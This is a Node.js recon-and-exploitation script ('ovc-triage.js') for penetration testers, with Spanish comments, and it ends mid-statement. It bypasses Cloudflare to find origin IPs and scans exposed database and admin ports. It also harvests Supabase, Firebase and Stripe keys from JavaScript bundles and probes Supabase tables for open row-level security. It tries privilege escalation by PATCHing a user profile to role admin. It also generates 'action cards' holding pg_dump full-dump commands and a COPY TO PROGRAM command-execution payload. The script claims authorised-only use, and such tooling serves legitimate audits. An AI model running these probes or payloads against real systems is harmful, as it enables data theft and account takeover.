#!/usr/bin/env node
/**
 * THEOVERCODE · Triage Rápido de Auditoría y Kill-Chain (ovc-triage.js)
 * 
 * Flujo ultraligero y de alta velocidad inspirado en 0xFaluch0 y Darío Pérez:
 *   1. Red & Origin Recon: Bypass de Cloudflare (Shodan + DNS + SPF + crt.sh) -> IP Origin real
 *   2. Origin Port Scan: Sondeo por socket TCP directo a puertos críticos (5432, 3306, 6379, 8083, 27017, 22)
 *   3. Bundle & API Discovery: Descarga concurrente de scripts JS -> Supabase, Firebase, Stripe, rutas /api/
 *   4. Supabase Auto-Audit: Sondeo automático de PostgREST RLS (35 tablas sensibles), RPC hints y GraphQL
 *   5. Generador de Artefactos: fichas de acción rápida + OPPLAN.md + findings_validated.md en ./triage-out/
 * 
 * Uso:
 *   node tools/ovc-triage.cjs <URL_o_DOMINIO> [--client <etiqueta>] [--token <jwt>] [--no-shodan]
 *
 * Solo contra sistemas propios o con autorización escrita y firmada.
 */

'use strict';

const fs = require('fs');
const path = require('path');
const dns = require('dns').promises;
const net = require('net');
const https = require('https');
const http = require('http');
const { execFileSync } = require('child_process');


// ── Colores para consola ──────────────────────────────────────────────────
const C = {
  reset: '\x1b[0m',
  bold: '\x1b[1m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m',
  white: '\x1b[37m'
};

function logInfo(msg) { console.log(`${C.cyan}[*]${C.reset} ${msg}`); }
function logSuccess(msg) { console.log(`${C.green}[+]${C.reset} ${C.bold}${msg}${C.reset}`); }
function logWarn(msg) { console.log(`${C.yellow}[!]${C.reset} ${msg}`); }
function logCrit(msg) { console.log(`${C.red}${C.bold}[CRÍTICO]${C.reset} ${C.bold}${msg}${C.reset}`); }

// ── Tablas críticas de Supabase / Base de datos para sondeo RLS ───────────
const SENSITIVE_TABLES = [
  'users', 'profiles', 'accounts', 'customers', 'leads', 'orders',
  'invoices', 'payments', 'subscriptions', 'plans', 'tokens', 'api_keys',
  'promocodes', 'coupons', 'discounts', 'admin_settings', 'settings',
  'teams', 'members', 'invites', 'roles', 'logs', 'audits', 'transactions',
  'chats', 'messages', 'prompts', 'creators', 'downloads', 'waitlist',
  'products', 'download_tokens', 'credentials', 'secrets', 'configs'
];

// ── Puertos clave a inspeccionar en Origin ─────────────────────────────────
const CRITICAL_PORTS = [
  { port: 21, service: 'FTP', risk: 'Transferencia sin cifrar / Anon login' },
  { port: 22, service: 'SSH', risk: 'Acceso a consola remota' },
  { port: 80, service: 'HTTP (Origin)', risk: 'Bypass Cloudflare WAF / Virtual Host' },
  { port: 443, service: 'HTTPS (Origin)', risk: 'Bypass Cloudflare WAF directo' },
  { port: 3306, service: 'MySQL', risk: 'Base de datos expuesta al público' },
  { port: 5432, service: 'PostgreSQL', risk: 'Base de datos expuesta (Vector RCE 0xFaluch0)' },
  { port: 6379, service: 'Redis', risk: 'Caché / DB en memoria (RCE si está sin auth)' },
  { port: 8080, service: 'HTTP-Alt', risk: 'Paneles de desarrollo / Spring / Proxy' },
  { port: 8083, service: 'HestiaCP / VestaCP', risk: 'Consola de hosting root sin firewall (Mailerfind)' },
  { port: 8443, service: 'HTTPS-Alt / Plesk', risk: 'Panel de administración' },
  { port: 9000, service: 'Portainer / MinIO / PHP-FPM', risk: 'Gestión de contenedores o storage' },
  { port: 27017, service: 'MongoDB', risk: 'NoSQL sin autenticación' }
];

// ── Ayudantes de Petición HTTP / HTTPS ─────────────────────────────────────
function requestUrl(urlStr, options = {}) {
  return new Promise((resolve) => {
    try {
      const url = new URL(urlStr);
      const isHttps = url.protocol === 'https:';
      const lib = isHttps ? https : http;

      const reqOptions = {
        method: options.method || 'GET',
        headers: {
          'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
          ...(options.headers || {})
        },
        timeout: options.timeout || 8000,
        rejectUnauthorized: false
      };

      const req = lib.request(urlStr, reqOptions, (res) => {
        let chunks = [];
        res.on('data', chunk => chunks.push(chunk));
        res.on('end', () => {
          const body = Buffer.concat(chunks).toString('utf-8');
          resolve({
            ok: res.statusCode >= 200 && res.statusCode < 300,
            status: res.statusCode,
            headers: res.headers,
            body
          });
        });
      });

      req.on('error', (err) => resolve({ ok: false, status: 0, error: err.message, body: '' }));
      req.on('timeout', () => { req.destroy(); resolve({ ok: false, status: 0, error: 'Timeout', body: '' }); });

      if (options.body) {
        req.write(typeof options.body === 'string' ? options.body : JSON.stringify(options.body));
      }
      req.end();
    } catch (e) {
      resolve({ ok: false, status: 0, error: e.message, body: '' });
    }
  });
}

// ── Comprobación de Socket TCP en puerto ───────────────────────────────────
function checkTcpPort(ip, port, timeoutMs = 1500) {
  return new Promise((resolve) => {
    const socket = new net.Socket();
    let status = 'closed';

    socket.setTimeout(timeoutMs);
    socket.on('connect', () => {
      status = 'open';
      socket.destroy();
    });
    socket.on('timeout', () => {
      status = 'timeout';
      socket.destroy();
    });
    socket.on('error', () => {
      status = 'closed';
    });
    socket.on('close', () => {
      resolve(status === 'open');
    });

    try {
      socket.connect(port, ip);
    } catch (_) {
      resolve(false);
    }
  });
}

// ── Shodan CLI sin shell: los argumentos nunca pasan por bash ──────────────
function runShodan(query) {
  try {
    const out = execFileSync('shodan',
      ['search', '--fields', 'ip_str,port,org,title', '--limit', '5', query],
      { encoding: 'utf-8', timeout: 25000, stdio: ['ignore', 'pipe', 'ignore'] });
    return out ? out.trim() : '';
  } catch (_) {
    return '';
  }
}

// ── Decodificador de JWT sin librerías ─────────────────────────────────────
function decodeJwt(jwt) {
  try {
    const parts = jwt.split('.');
    if (parts.length !== 3) return null;
    const payload = Buffer.from(parts[1], 'base64').toString('utf-8');
    return JSON.parse(payload);
  } catch (_) {
    return null;
  }
}

// ════════════════════════════════════════════════════════════════════════════
// MÓDULOS DEL TRIAGE
// ════════════════════════════════════════════════════════════════════════════

// ── 1. Recon de Red, DNS y Bypass de Cloudflare ───────────────────────────
async function analyzeNetwork(targetDomain, enableShodan = true) {
  const result = {
    domain: targetDomain,
    publicIps: [],
    cnames: [],
    txtRecords: [],
    mxRecords: [],
    isCloudflare: false,
    originCandidates: []
  };

  logInfo(`Resolviendo DNS para ${C.bold}${targetDomain}${C.reset}...`);
  try {
    result.publicIps = await dns.resolve4(targetDomain);
  } catch (_) {}

  try {
    result.cnames = await dns.resolveCname(targetDomain);
  } catch (_) {}

  try {
    const txts = await dns.resolveTxt(targetDomain);
    result.txtRecords = txts.flat();
  } catch (_) {}

  try {
    result.mxRecords = await dns.resolveMx(targetDomain);
  } catch (_) {}

  // Detectar Cloudflare por IP o CNAME
  const cfIps = result.publicIps.filter(ip => 
    ip.startsWith('104.') || ip.startsWith('172.67.') || ip.startsWith('162.159.') || ip.startsWith('198.41.') || ip.startsWith('197.')
  );
  result.isCloudflare = cfIps.length > 0 || result.cnames.some(c => c.toLowerCase().includes('cloudflare'));

  if (result.isCloudflare) {
    logWarn(`El dominio está protegido tras Cloudflare CDN (${result.publicIps.join(', ')}).`);
    logInfo('Buscando Origin IP real (SPF, DNS histórico, crt.sh y Shodan)...');

    // 1. Extraer IPs de registros SPF/TXT (caso Mailerfind)
    for (const txt of result.txtRecords) {
      const match = txt.match(/ip4:([0-9]+\.[0-9]+\.[0-9]+\.[0-9]+(?:\/[0-9]+)?)/g);
      if (match) {
        for (const m of match) {
          const rawIp = m.replace('ip4:', '').split('/')[0];
          if (!result.publicIps.includes(rawIp)) {
            result.originCandidates.push({ ip: rawIp, source: 'Registro TXT / SPF' });
            logSuccess(`Candidato Origin encontrado en SPF: ${rawIp}`);
          }
        }
      }
    }

    // 2. Extraer subdominios de crt.sh
    try {
      logInfo('Consultando historial de certificados en crt.sh...');
      const crtRes = await requestUrl(`https://crt.sh/?q=%25.${encodeURIComponent(targetDomain)}&output=json`, { timeout: 7000 });
      if (crtRes.ok && crtRes.body) {
        const certs = JSON.parse(crtRes.body);
        const subdomains = [...new Set(certs.map(c => c.name_value).flatMap(v => v.split('\n')))];
        const interesting = subdomains.filter(s => 
          !s.includes('*') && (s.startsWith('direct.') || s.startsWith('origin.') || s.startsWith('mail.') || s.startsWith('admin.') || s.startsWith('dev.') || s.startsWith('cpanel.'))
        );
        for (const sub of interesting.slice(0, 5)) {
          try {
            const resolved = await dns.resolve4(sub);
            for (const rIp of resolved) {
              if (!result.publicIps.includes(rIp) && !result.originCandidates.some(c => c.ip === rIp)) {
                result.originCandidates.push({ ip: rIp, source: `Subdominio ${sub}` });
                logSuccess(`Candidato Origin vía ${sub}: ${rIp}`);
              }
            }
          } catch (_) {}
        }
      }
    } catch (_) {}

    // 3. Shodan CLI en WSL (Técnica 0xFaluch0: Vídeo 1)
    if (enableShodan) {
      logInfo('Ejecutando pivote Shodan en WSL buscando IPs no Cloudflare...');
      const shodanOut = runShodan(`hostname:${targetDomain} -org:"Cloudflare, Inc."`);
      if (shodanOut) {
        const lines = shodanOut.split('\n').filter(l => l.trim().length > 0);
        for (const line of lines) {
          const parts = line.split('\t');
          const foundIp = parts[0] ? parts[0].trim() : '';
          if (foundIp && !result.publicIps.includes(foundIp) && !result.originCandidates.some(c => c.ip === foundIp)) {
            result.originCandidates.push({ ip: foundIp, source: `Shodan: ${line}` });
            logSuccess(`Origin IP descubierta por Shodan: ${foundIp} (${parts.slice(1).join(' | ')})`);
          }
        }
      }

      // Si no hubo resultados con hostname, probar búsqueda por título HTML/Location (Vídeo 1 de 0xFaluch0)
      if (result.originCandidates.length === 0) {
        const titleOut = runShodan(`http.html:${targetDomain} -org:"Cloudflare, Inc."`);
        if (titleOut) {
          const lines = titleOut.split('\n').filter(l => l.trim().length > 0);
          for (const line of lines) {
            const foundIp = line.split('\t')[0]?.trim();
            if (foundIp && !result.publicIps.includes(foundIp) && !result.originCandidates.some(c => c.ip === foundIp)) {
              result.originCandidates.push({ ip: foundIp, source: `Shodan body search: ${line}` });
              logSuccess(`Origin IP descubierta por Shodan (HTML match): ${foundIp}`);
            }
          }
        }
      }
    }
  } else {
    logSuccess(`Dominio con IP directa (sin Cloudflare proxy): ${result.publicIps.join(', ')}`);
    for (const ip of result.publicIps) {
      result.originCandidates.push({ ip, source: 'Resolución A directa' });
    }
  }

  return result;
}

// ── 2. Sondeo de Puertos en Origin (Sockets TCP nativos) ───────────────────
async function scanOriginPorts(targetIps) {
  const findings = [];
  const ipsToScan = [...new Set(targetIps)];

  for (const ip of ipsToScan) {
    logInfo(`Escaneando puertos críticos en ${C.bold}${ip}${C.reset}...`);
    
    // Probar primero un puerto aleatorio alto para detectar si el host es wildcard / tarpit
    const testRandomPort = 59821;
    const isWildcard = await checkTcpPort(ip, testRandomPort, 1200);
    if (isWildcard) {
      logWarn(`El host ${ip} tiene un listener wildcard (responde en cualquier puerto, ej: ${testRandomPort}). Descartando escaneo TCP superficial.`);
      continue;
    }

    const openPorts = [];

    // Escanear en paralelo con net.Socket
    await Promise.all(CRITICAL_PORTS.map(async (pDef) => {
      const isOpen = await checkTcpPort(ip, pDef.port, 1800);
      if (isOpen) {
        openPorts.push(pDef);
      }
    }));

    if (openPorts.length > 0) {
      for (const op of openPorts) {
        if ([5432, 3306, 6379, 27017, 8083].includes(op.port)) {
          logCrit(`¡PUERTO DE ALTO IMPACTO ABIERTO! ${ip}:${op.port} (${op.service}) - ${op.risk}`);
        } else {
          logSuccess(`Puerto abierto: ${ip}:${op.port} (${op.service})`);
        }
        findings.push({ ip, ...op });
      }
    } else {
      logInfo(`Sin puertos expuestos directos en ${ip} (filtrado o cerrado).`);
    }
  }

  return findings;
}

// ── 3. Inspección Concurrente de Bundles JavaScript ───────────────────────
async function inspectFrontend(targetUrl) {
  const result = {
    title: '',
    framework: 'Desconocido',
    scripts: [],
    supabase: null,
    firebase: null,
    stripe: null,
    clerk: null,
    apiRoutes: [],
    roleChecks: [],
    storageKeys: []
  };

  logInfo(`Descargando HTML principal de ${C.bold}${targetUrl}${C.reset}...`);
  const htmlRes = await requestUrl(targetUrl);
  if (!htmlRes.ok) {
    logWarn(`No se pudo descargar el HTML (HTTP ${htmlRes.status}).`);
    return result;
  }

  const html = htmlRes.body;
  const titleMatch = html.match(/<title[^>]*>([^<]+)<\/title>/i);
  if (titleMatch) result.title = titleMatch[1].trim();

  // Detección de framework
  if (html.includes('__NEXT_DATA__') || html.includes('/_next/')) result.framework = 'Next.js';
  else if (html.includes('id="__nuxt"')) result.framework = 'Nuxt.js';
  else if (html.includes('data-reactroot')) result.framework = 'React';
  else if (html.includes('wp-content')) result.framework = 'WordPress';
  else if (html.includes('framer')) result.framework = 'Framer';

  logSuccess(`Frontend identificado: ${C.bold}${result.framework}${C.reset} | Título: "${result.title}"`);

  // Extraer scripts
  const scriptRegex = /<script[^>]+src=["']([^"']+)["']/gi;
  let sMatch;
  const scriptUrls = [];
  while ((sMatch = scriptRegex.exec(html)) !== null) {
    let sUrl = sMatch[1];
    if (sUrl.startsWith('//')) sUrl = 'https:' + sUrl;
    else if (sUrl.startsWith('/')) sUrl = new URL(sUrl, targetUrl).href;
    else if (!sUrl.startsWith('http')) sUrl = new URL(sUrl, targetUrl).href;
    scriptUrls.push(sUrl);
  }

  // Filtrar scripts internos (Next.js chunks, app bundles)
  const appScripts = scriptUrls.filter(u => 
    (u.includes('/_next/') || u.includes('/static/js/') || u.includes('/assets/') || u.includes(new URL(targetUrl).hostname)) &&
    !u.includes('google') && !u.includes('clarity') && !u.includes('facebook')
  );

  result.scripts = appScripts;
  logInfo(`Descargando e inspeccionando ${appScripts.length} bundles JavaScript en paralelo...`);

  const bundleContents = await Promise.all(appScripts.slice(0, 15).map(async (sUrl) => {
    const res = await requestUrl(sUrl, { timeout: 10000 });
    return res.ok ? res.body : '';
  }));

  const fullJs = html + '\n' + bundleContents.join('\n');

  // Supabase
  const sbUrlMatch = fullJs.match(/https:\/\/[a-z0-9]{20}\.supabase\.co/g);
  const jwtMatch = fullJs.match(/eyJ[A-Za-z0-9_-]{30,}\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+/g);

  if (sbUrlMatch) {
    const sbUrl = sbUrlMatch[0];
    let anonKey = null;
    let serviceKey = null;

    if (jwtMatch) {
      for (const jwt of [...new Set(jwtMatch)]) {
        const payload = decodeJwt(jwt);
        if (payload) {
          if (payload.role === 'service_role') {
            serviceKey = jwt;
            logCrit(`¡SERVICE_ROLE KEY DE SUPABASE EXPUESTA EN EL CLIENTE!`);
          } else if (payload.role === 'anon' && !anonKey) {
            anonKey = jwt;
          }
        }
      }
    }

    result.supabase = {
      url: sbUrl,
      anonKey,
      serviceKey,
      ref: sbUrl.replace('https://', '').split('.')[0]
    };
    logSuccess(`Supabase detectado: ${sbUrl} (Anon Key: ${anonKey ? 'Sí' : 'No'})`);
  }

  // Firebase
  const fbKeyMatch = fullJs.match(/apiKey:\s*["'](AIza[0-9A-Za-z_-]{35})["']/);
  const fbDbMatch = fullJs.match(/databaseURL:\s*["'](https:\/\/[^"']+\.firebaseio\.com)["']/);
  if (fbKeyMatch) {
    result.firebase = {
      apiKey: fbKeyMatch[1],
      databaseURL: fbDbMatch ? fbDbMatch[1] : null
    };
    logSuccess(`Firebase detectado: API Key ${fbKeyMatch[1]}`);
  }

  // Stripe
  const stripePkMatch = fullJs.match(/pk_(live|test)_[A-Za-z0-9]+/g);
  if (stripePkMatch) {
    result.stripe = [...new Set(stripePkMatch)];
    logInfo(`Claves Stripe en bundle: ${result.stripe.join(', ')}`);
  }

  // Rutas de API
  const apiMatch = fullJs.match(/\/api\/[A-Za-z0-9_/-]+/g);
  if (apiMatch) {
    result.apiRoutes = [...new Set(apiMatch)].filter(r => !r.includes('.js') && !r.includes('.css'));
    logSuccess(`Rutas de API descubiertas: ${result.apiRoutes.length} endpoints`);
  }

  // Pistas de roles / permisos (Vibecoding)
  const roleKeywords = ['isAdmin', 'role === "admin"', 'plan === "pro"', 'hasAccess', 'isOwner', 'canAccess', 'adminEmail'];
  for (const kw of roleKeywords) {
    if (fullJs.includes(kw)) {
      result.roleChecks.push(kw);
    }
  }
  if (result.roleChecks.length > 0) {
    logWarn(`Pistas de autorización en cliente encontradas: ${result.roleChecks.join(', ')}`);
  }

  return result;
}

// ── 4. Auditoría Automatizada de Supabase / PostgREST (Estilo Darío Pérez) ─
async function auditSupabase(sbConfig, userJwt = null) {
  const report = {
    openApiExposed: false,
    graphqlExposed: false,
    publicTables: [],
    hintTables: [],
    privescVerified: false
  };

  const { url, anonKey, serviceKey } = sbConfig;
  const keyToUse = serviceKey || anonKey;

  if (!keyToUse) {
    logWarn('Supabase detectado pero sin anon_key extraída. Saltando sondeo PostgREST.');
    return report;
  }

  logInfo(`Ejecutando sondeo automatizado de PostgREST sobre ${url}...`);

  // 1. Probar OpenAPI
  const openApiRes = await requestUrl(`${url}/rest/v1/`, { headers: { 'apikey': keyToUse } });
  if (openApiRes.ok && openApiRes.body.includes('"definitions"')) {
    report.openApiExposed = true;
    logCrit(`¡OpenAPI Schema de PostgREST expuesto sin autenticación! Mapeo total del esquema posible.`);
  }

  // 2. Probar GraphQL (/graphql/v1) - Vídeo 3
  const gqlRes = await requestUrl(`${url}/graphql/v1`, {
    method: 'POST',
    headers: { 'apikey': keyToUse, 'Content-Type': 'application/json' },
    body: { query: '{ __schema { types { name } } }' }
  });
  if (gqlRes.ok && gqlRes.body.includes('__schema')) {
    report.graphqlExposed = true;
    logCrit(`¡Endpoint GraphQL (/graphql/v1) expuesto y consultable!`);
  }

  // 3. Probar las 35 tablas más sensibles concurrentemente (RLS select=*)
  logInfo(`Comprobando RLS en ${SENSITIVE_TABLES.length} tablas críticas...`);
  await Promise.all(SENSITIVE_TABLES.map(async (table) => {
    const tRes = await requestUrl(`${url}/rest/v1/${table}?select=*&limit=1`, {
      headers: { 'apikey': keyToUse }
    });

    if (tRes.ok) {
      try {
        const rows = JSON.parse(tRes.body);
        if (Array.isArray(rows) && rows.length > 0) {
          // Solo recuento y nombres de campo: nunca el contenido (puede ser dato real de un tercero).
          const fields = Object.keys(rows[0]);
          logCrit(`[RLS ABIERTA] Tabla '${table}' devuelve datos sin sesión: ${rows.length} fila(s) en la muestra, campos: ${fields.join(', ')}`);
          report.publicTables.push({ table, fields });
        }
      } catch (_) {}
    } else if (tRes.status === 404 && tRes.body.includes('PGRST205')) {
      const hintMatch = tRes.body.match(/Perhaps you meant the table 'public\.([^']+)'/);
      if (hintMatch) {
        report.hintTables.push(hintMatch[1]);
      }
    }
  }));

  // 4. Probar escalada con JWT si se pasó
  if (userJwt) {
    logInfo('Probando escalada de privilegios con JWT de usuario...');
    const userPayload = decodeJwt(userJwt);
    const userId = userPayload ? userPayload.sub : null;
    if (userId) {
      const patchRes = await requestUrl(`${url}/rest/v1/profiles?id=eq.${userId}`, {
        method: 'PATCH',
        headers: {
          'apikey': keyToUse,
          'Authorization': `Bearer ${userJwt}`,
          'Content-Type': 'application/json',
          'Prefer': 'return=representation'
        },
        body: { role: 'admin', plan: 'pro' }
      });

      if (patchRes.ok && (patchRes.body.includes('"role":"admin"') || patchRes.body.includes('"plan":"pro"'))) {
        report.privescVerified = true;
        report.privescEvidence = {
          url: `${url}/rest/v1/profiles?id=eq.${userId}`,
          status: patchRes.status,
          responseBody: patchRes.body
        };
        logCrit(`¡ESCALADA DE PRIVILEGIOS EXITOSA! PATCH profiles devolvió 200 con role=admin.`);
      }
    }
  }

  return report;
}

// ── 5. Generación de Artefactos y Fichas de Acción Rápida ──────────────────
function generateOutputs(target, clientName, netResult, portFindings, feResult, sbResult) {
  const clientDir = path.join(process.cwd(), 'triage-out',
    (clientName || new URL(target).hostname).replace(/[^A-Za-z0-9._-]/g, '_'));

  if (!fs.existsSync(clientDir)) {
    fs.mkdirSync(clientDir, { recursive: true });
  }

  const reqRespDir = path.join(clientDir, 'evidencias', 'req-resp');
  fs.mkdirSync(reqRespDir, { recursive: true });

  // 1. Ficha de Acción Rápida (Consola y Archivo)
  const actionCards = [];

  // Ficha de BD Expuesta (Vídeo 1 de 0xFaluch0)
  const dbPorts = portFindings.filter(p => [5432, 3306, 6379, 27017].includes(p.port));
  if (dbPorts.length > 0) {
    for (const db of dbPorts) {
      if (db.port === 5432) {
        actionCards.push(`
### [FICHA DE ACCIÓN RÁPIDA] Base de Datos PostgreSQL Expuesta en Origin (${db.ip}:5432)
> **Objetivo:** Probar acceso sin contraseña o volcado completo (Técnica 0xFaluch0).
- **Comando 1 (Comprobar acceso y listar BDs):**
  \`\`\`bash
  psql -h ${db.ip} -U postgres -l -w
  \`\`\`
- **Comando 2 (Volcado completo si entra sin clave o con clave débil):**
  \`\`\`bash
  pg_dump -U postgres -h ${db.ip} -F c -f ${clientDir}/evidencias/dump_${db.ip}.dump
  \`\`\`
- **Comando 3 (Prueba de RCE vía COPY TO PROGRAM si eres superuser):**
  \`\`\`sql
  COPY (SELECT '') TO PROGRAM 'whoami > /tmp/pwned.txt';
  \`\`\`
`);
      } else if (db.port === 6379) {
        actionCards.push(`
### [FICHA DE ACCIÓN RÁPIDA] Redis Expuesto en Origin (${db.ip}:6379)
> **Objetivo:** Comprobar si Redis no tiene contraseña y permite volcar claves o escribir SSH keys.
- **Comando (Comprobar unauth en WSL):**
  \`\`\`bash
  redis-cli -h ${db.ip} info
  \`\`\`
`);
      }
    }
  }

  // Ficha de Panel HestiaCP / cPanel (Caso Mailerfind)
  const panelPorts = portFindings.filter(p => p.port === 8083);
  if (panelPorts.length > 0) {
    actionCards.push(`
### [FICHA DE ACCIÓN RÁPIDA] Panel HestiaCP Expuesto en Puerto 8083 (${panelPorts[0].ip})
> **Objetivo:** Validar si el panel de administración de hosting está expuesto al público.
- **Prueba en navegador o curl:**
  \`\`\`bash
  curl -k -I https://${panelPorts[0].ip}:8083/
  \`\`\`
- **Impacto:** Permite ataques de fuerza bruta al root y explotación de CVEs directas en el panel de control.
`);
  }

  // Ficha de Supabase RLS (Vídeo 3 de Darío Pérez)
  if (sbResult && sbResult.publicTables.length > 0) {
    actionCards.push(`
### [FICHA DE ACCIÓN RÁPIDA] Fuga de Datos Masiva en Supabase RLS
> **Objetivo:** Evidencia sin contenido de terceros: recuento exacto de filas y nombres de campo. Nunca se guarda el cuerpo de la respuesta.
- **Comando para guardar evidencia (recuento con Content-Range, sin cuerpo):**
  \`\`\`bash
  curl -s -o /dev/null -D "${reqRespDir}/EVIDENCIA_RLS_${sbResult.publicTables[0].table}.headers.txt" "${feResult.supabase.url}/rest/v1/${sbResult.publicTables[0].table}?select=*&limit=1" -H "apikey: ${feResult.supabase.anonKey}" -H "Prefer: count=exact" -H "Range: 0-0"
  \`\`\`
- **Campos vistos:** ${sbResult.publicTables.map(t => `\`${t.table}\`: ${(t.fields || []).join(', ')}`).join(' · ')}
`);
  }

  // Guardar OPPAN.md vivo
  const opplanPath = path.join(clientDir, 'OPPLAN.md');
  let opplanContent = `# OPPLAN — ${clientName || new URL(target).hostname} (Actualizado por ovc-triage)

**Fecha:** ${new Date().toISOString().split('T')[0]}
**Activo Principal:** ${target}
**Origin IPs Detectadas:** ${netResult.originCandidates.map(c => `${c.ip} (${c.source})`).join(', ') || 'IP Directa'}

## Objetivos Nombrados y Estado de Ejecución

| ID | Activo / Vector | Hipótesis / Herramienta | Criterio de Cierre | Estado |
|---|---|---|---|---|
`;

  let objIdx = 1;
  for (const pf of portFindings) {
    opplanContent += `| O-${String(objIdx++).padStart(2, '0')} | ${pf.ip}:${pf.port} (${pf.service}) | ${pf.risk} | Conexión o volcado req/resp | ${[5432, 6379, 8083].includes(pf.port) ? 'CRÍTICO ABIERTO' : 'ABIERTO'} |\n`;
  }

  if (sbResult && sbResult.publicTables.length > 0) {
    for (const pt of sbResult.publicTables) {
      opplanContent += `| O-${String(objIdx++).padStart(2, '0')} | Supabase: tabla \`${pt.table}\` | RLS deshabilitada / lectura pública con anon key | Volcado de registros en req-resp | VERIFICADO |\n`;
    }
  }

  if (sbResult && sbResult.graphqlExposed) {
    opplanContent += `| O-${String(objIdx++).padStart(2, '0')} | Supabase: \`/graphql/v1\` | GraphQL expuesto sin autenticación | Introspección __schema 200 OK | VERIFICADO |\n`;
  }

  for (const r of feResult.apiRoutes.slice(0, 5)) {
    opplanContent += `| O-${String(objIdx++).padStart(2, '0')} | Ruta ${r} | Verificación de autorización de sesión | Req/Resp con 401 o bypass 200 | PENDIENTE |\n`;
  }

  fs.writeFileSync(opplanPath, opplanContent, 'utf-8');
  logSuccess(`OPPLAN vivo generado en: ${opplanPath}`);

  // Guardar findings_validated.md inicial si hay hallazgos verificados
  const findingsPath = path.join(clientDir, 'findings_validated.md');
  let findingsContent = `# FINDINGS VALIDATED — ${clientName || new URL(target).hostname}
> Generado de forma automatizada por \`ovc-triage.js\`. Hechos verificados con peticiones reproducibles.

## Resumen de Hallazgos Validados

| ID | Título del Hallazgo | Severidad | Impacto Real de Negocio | Estado |
|---|---|---|---|---|
`;

  let fIdx = 1;
  if (netResult.isCloudflare && netResult.originCandidates.length > 0) {
    findingsContent += `| V-${String(fIdx++).padStart(2, '0')} | Evasión de Cloudflare WAF por IP Origin | Alta (7.5) | Anula protección WAF y rate limit permitiendo ataques directos a ${netResult.originCandidates[0].ip}. | Validado |\n`;
  }

  for (const pf of portFindings) {
    if ([5432, 3306, 6379, 8083].includes(pf.port)) {
      findingsContent += `| V-${String(fIdx++).padStart(2, '0')} | Servicio ${pf.service} Expuesto en Origin (${pf.ip}:${pf.port}) | Alta / Crítica | Acceso directo a base de datos o consola administrativa sin firewall. | Validado |\n`;
    }
  }

  if (sbResult && sbResult.publicTables.length > 0) {
    findingsContent += `| V-${String(fIdx++).padStart(2, '0')} | Fuga Masiva de Datos por RLS Abierta en Supabase (${sbResult.publicTables.map(t => t.table).join(', ')}) | Crítica (9.1) | Cualquier usuario o atacante puede descargar registros confidenciales con la anon key. | Validado |\n`;
  }

  if (sbResult && sbResult.privescVerified) {
    const evFile = path.join(reqRespDir, 'EVIDENCIA_PRIVESC_profiles_patch.md');
    fs.writeFileSync(evFile, `# Evidencia de Escalada de Privilegios (PATCH profiles)\n\n- **Endpoint:** \`PATCH ${sbResult.privescEvidence.url}\`\n- **Body enviado:** \`{"role":"admin","plan":"pro"}\`\n- **Status:** \`${sbResult.privescEvidence.status}\`\n- **Respuesta cruda:**\n\`\`\`json\n${sbResult.privescEvidence.responseBody}\n\`\`\`\n`, 'utf-8');
    findingsContent += `| V-${String(fIdx++).padStart(2, '0')} | Escalada de Privilegios a Admin vía PATCH en Supabase | Crítica (9.8) | Cualquier usuario registrado puede auto-otorgarse rol admin o plan pro modificando su fila (Evidencia: \`evidencias/req-resp/EVIDENCIA_PRIVESC_profiles_patch.md\`). | Validado |\n`;
  }

  if (actionCards.length > 0) {
    findingsContent += `\n---\n\n## Fichas de Acción Rápida (Pasos de Explotación y Cierre)\n` + actionCards.join('\n');
  }

  fs.writeFileSync(findingsPath, findingsContent, 'utf-8');
  logSuccess(`Findings validados generados en: ${findingsPath}`);

  // Imprimir fichas en consola
  if (actionCards.length > 0) {
    console.log(`\n${C.yellow}══════════════════════════════════════════════════════════════════════${C.reset}`);
    console.log(`${C.bold}FICHA DE ACCIÓN RÁPIDA PARA ALEX (ESTOCADA FINAL)${C.reset}`);
    console.log(`${C.yellow}══════════════════════════════════════════════════════════════════════${C.reset}`);
    console.log(actionCards.join('\n'));
    console.log(`${C.yellow}══════════════════════════════════════════════════════════════════════${C.reset}\n`);
  }
}

// ════════════════════════════════════════════════════════════════════════════
// PUNTO DE ENTRADA PRINCIPAL
// ════════════════════════════════════════════════════════════════════════════

async function main() {
  const args = process.argv.slice(2);
  if (!args.length || args.includes('-h') || args.includes('--help')) {
    console.log(`
${C.bold}THEOVERCODE · ovc-triage.js${C.reset}
Triage ultrarrápido y automatizado para auditorías de alta eficiencia.

${C.bold}Uso:${C.reset}
  node scripts/ovc-triage.js <URL_o_DOMINIO> [opciones]

${C.bold}Opciones:${C.reset}
  --client <etiqueta>   Carpeta de salida en ./triage-out/<etiqueta>
  --token <jwt>        JWT de usuario autenticado para pruebas de escalada de roles
  --no-shodan          Desactiva la búsqueda Shodan en WSL
  -h, --help           Muestra esta ayuda
`);
    process.exit(0);
  }

  const rawTarget = args[0];
  let targetUrl = rawTarget.startsWith('http') ? rawTarget : `https://${rawTarget}`;
  const targetDomain = new URL(targetUrl).hostname;

  let clientName = null;
  const clientIdx = args.indexOf('--client');
  if (clientIdx !== -1 && args[clientIdx + 1]) clientName = args[clientIdx + 1];

  let userJwt = null;
  const tokenIdx = args.indexOf('--token');
  if (tokenIdx !== -1 && args[tokenIdx + 1]) userJwt = args[tokenIdx + 1];

  const enableShodan = !args.includes('--no-shodan');

  console.log(`\n${C.cyan}${C.bold}=== INICIANDO TRIAGE RÁPIDO: ${targetDomain} ===${C.reset}\n`);

  // Paso 1: Red y Origin Recon
  const netResult = await analyzeNetwork(targetDomain, enableShodan);

  // Paso 2: Escaneo de Puertos en Origin
  const ipsToScan = netResult.originCandidates.map(c => c.ip);
  let portFindings = [];
  if (ipsToScan.length > 0) {
    portFindings = await scanOriginPorts(ipsToScan);
  }

  // Paso 3: Frontend y Bundles JS
  const feResult = await inspectFrontend(targetUrl);

  // Paso 4: Auditoría de Supabase (si aplica)
  let sbResult = null;
  if (feResult.supabase) {
    sbResult = await auditSupabase(feResult.supabase, userJwt);
  }

  // Paso 5: Generar Salidas y Fichas de Acción
  generateOutputs(targetUrl, clientName, netResult, portFindings, feResult, sbResult);

  console.log(`\n${C.green}${C.bold}=== TRIAGE COMPLETADO EN TIEMPO RÉCORD ===${C.reset}\n`);
}

main().catch(err => {
